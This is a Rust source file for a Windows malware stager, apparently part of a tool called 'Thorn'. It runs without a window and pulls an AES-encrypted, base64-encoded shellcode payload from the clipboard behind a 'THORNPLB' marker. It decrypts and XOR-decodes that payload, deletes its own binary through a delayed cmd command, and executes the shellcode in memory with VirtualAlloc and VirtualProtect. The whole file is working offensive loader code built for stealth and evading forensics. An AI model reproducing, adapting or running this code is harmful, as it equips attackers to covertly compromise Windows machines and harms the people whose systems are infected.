// Build as a GUI subsystem app — no console window is allocated when the
// stager runs, so the beacon loop runs invisibly in the background.
#![windows_subsystem = "windows"]

mod config;
mod dynload;

use aes::Aes256;
use base64::{engine::general_purpose::STANDARD as B64, Engine};
use cbc::cipher::{block_padding::Pkcs7, BlockDecryptMut, KeyIvInit};
use std::ffi::c_void;
use std::os::windows::process::CommandExt;

type Aes256CbcDec = cbc::Decryptor<Aes256>;

const CREATE_NO_WINDOW: u32 = 0x0800_0000;
const MEM_COMMIT_RESERVE: u32 = 0x3000;
const PAGE_READWRITE:     u32 = 0x04;
const PAGE_EXECUTE_READ:  u32 = 0x20;

// Magic prefix that identifies a clipboard payload. Everything after it is
// base64( AES-256-CBC( shellcode ) ).  A clipboard without this prefix is
// ignored entirely — the stager never writes arbitrary clipboard text to disk.
const CLIP_MAGIC: &str = "THORNPLB";

fn self_delete() {
    if let Ok(path) = std::env::current_exe() {
        let cmd = format!("ping -n 3 127.0.0.1 >nul && del /f /q \"{}\"", path.display());
        let _ = std::process::Command::new("cmd")
            .args(["/c", &cmd])
            .creation_flags(CREATE_NO_WINDOW)
            .spawn();
    }
}

/// Decode a THORNLDR blob that contains a per-build XOR decoder stub.
/// (Same logic as direct_exec — bypasses the in-shellcode decoder by
/// decrypting here and patching the header JMP to skip the decoder.)
fn decode_blob(encrypted: &[u8]) -> Vec<u8> {
    if encrypted.len() < 56 || encrypted[0] != 0xEB || encrypted[1] != 0x0E {
        return encrypted.to_vec();
    }
    let xor_key   = encrypted[45];
    let pe_offset = u32::from_le_bytes(encrypted[8..12].try_into().unwrap_or([0; 4])) as usize;
    let pe_size   = u32::from_le_bytes(encrypted[12..16].try_into().unwrap_or([0; 4])) as usize;
    let decode_end = pe_offset.saturating_add(pe_size);

    let mut blob = encrypted.to_vec();
    if decode_end <= blob.len() {
        for b in &mut blob[56..decode_end] {
            *b ^= xor_key;
        }
    }
    blob[1] = 0x36; // JMP directly to stub, skipping decoder
    blob
}

/// Read the current clipboard text (CF_UNICODETEXT). Returns None if the
/// clipboard has no text or the Win32 APIs can't be resolved.
unsafe fn read_clipboard_text() -> Option<String> {
    let open  = dynload::open_clipboard()?;
    let close = dynload::close_clipboard()?;
    let avail = dynload::is_fmt_avail()?;
    let get   = dynload::get_clipboard_data()?;
    let lock  = dynload::global_lock()?;
    let unlock = dynload::global_unlock()?;

    if open(std::ptr::null_mut()) == 0 {
        return None;
    }
    let mut out: Option<String> = None;
    if avail(dynload::CF_UNICODETEXT) != 0 {
        let hmem = get(dynload::CF_UNICODETEXT);
        if !hmem.is_null() {
            let ptr = lock(hmem) as *const u16;
            if !ptr.is_null() {
                // Read UTF-16 until null terminator.
                let mut len = 0usize;
                while *ptr.add(len) != 0 { len += 1; }
                let slice = std::slice::from_raw_parts(ptr, len);
                out = String::from_utf16(slice).ok();
                let _ = unlock(hmem);
            }
        }
    }
    let _ = close();
    out
}

fn debug_log(msg: &str) {
    use std::io::Write;
    if std::env::var("THORN_DEBUG").is_err() { return; }
    if let Ok(tmp) = std::env::var("TEMP") {
        let path = std::path::PathBuf::from(tmp).join("thorn_clip.log");
        if let Ok(mut f) = std::fs::OpenOptions::new().create(true).append(true).open(&path) {
            let _ = writeln!(f, "{}", msg);
        }
    }
}

fn main() {
    debug_log("stager start");

    // 1. Read clipboard text.
    let clip = unsafe { match read_clipboard_text() {
        Some(t) => { debug_log(&format!("clipboard read OK: {} bytes", t.len())); t },
        None    => { debug_log("clipboard read FAILED — exiting"); return; },
    }};

    // 2. Locate the THORNPLB magic. No magic → not a payload → exit.
    let b64 = match clip.find(CLIP_MAGIC) {
        Some(i) => { debug_log(&format!("magic found at {}", i)); clip[i + CLIP_MAGIC.len()..].trim() },
        None    => { debug_log("magic NOT found — exiting"); return; },
    };
    debug_log(&format!("b64 payload: {} chars", b64.len()));

    // 3. base64-decode → encrypted bytes.
    let encrypted = match B64.decode(b64) {
        Ok(v)  => { debug_log(&format!("b64 decoded: {} bytes", v.len())); v },
        Err(e) => { debug_log(&format!("b64 decode FAILED: {:?} — exiting", e)); return; },
    };
    if encrypted.is_empty() { debug_log("encrypted empty — exiting"); return; }

    // 4. AES-256-CBC decrypt → shellcode.
    let (key, iv) = unsafe { (config::STAGER_CONFIG.key(), config::STAGER_CONFIG.iv()) };
    debug_log(&format!("key[0..8]={:02x?} iv[0..8]={:02x?}", &key[..8], &iv[..8]));
    let mut dec_buf = encrypted;
    let shellcode = match Aes256CbcDec::new(key.into(), iv.into())
        .decrypt_padded_mut::<Pkcs7>(&mut dec_buf)
    {
        Ok(sc) => { debug_log(&format!("aes decrypted: {} bytes", sc.len())); decode_blob(sc) },
        Err(e) => { debug_log(&format!("aes decrypt FAILED: {:?} — exiting", e)); return; },
    };
    debug_log(&format!("after decode_blob: {} bytes, [0..2]={:02x?}", shellcode.len(), &shellcode[..2]));

    // 5. Self-delete the stager binary, then execute the shellcode inline.
    self_delete();
    debug_log("calling exec_inline");
    unsafe { exec_inline(&shellcode) };
    debug_log("exec_inline returned");
}

unsafe fn exec_inline(sc: &[u8]) {
    let fn_va = match dynload::virtual_alloc()   { Some(f) => f, None => { debug_log("virtual_alloc resolve FAILED"); return; } };
    let fn_vp = match dynload::virtual_protect() { Some(f) => f, None => { debug_log("virtual_protect resolve FAILED"); return; } };

    let mem = fn_va(std::ptr::null_mut(), sc.len(), MEM_COMMIT_RESERVE, PAGE_READWRITE);
    if mem.is_null() { debug_log("VirtualAlloc returned NULL"); return; }
    debug_log(&format!("VirtualAlloc OK at {:p}, size {}", mem, sc.len()));

    std::ptr::copy_nonoverlapping(sc.as_ptr(), mem as *mut u8, sc.len());

    let mut old: u32 = 0;
    let vp_ok = fn_vp(mem, sc.len(), PAGE_EXECUTE_READ, &mut old);
    debug_log(&format!("VirtualProtect RX -> {}", vp_ok));

    // Call the shellcode as a Windows thread start routine in this thread.
    let shellcode_fn: unsafe extern "system" fn(*mut c_void) -> u32 =
        std::mem::transmute(mem);
    debug_log("jumping into shellcode");
    shellcode_fn(std::ptr::null_mut());
}
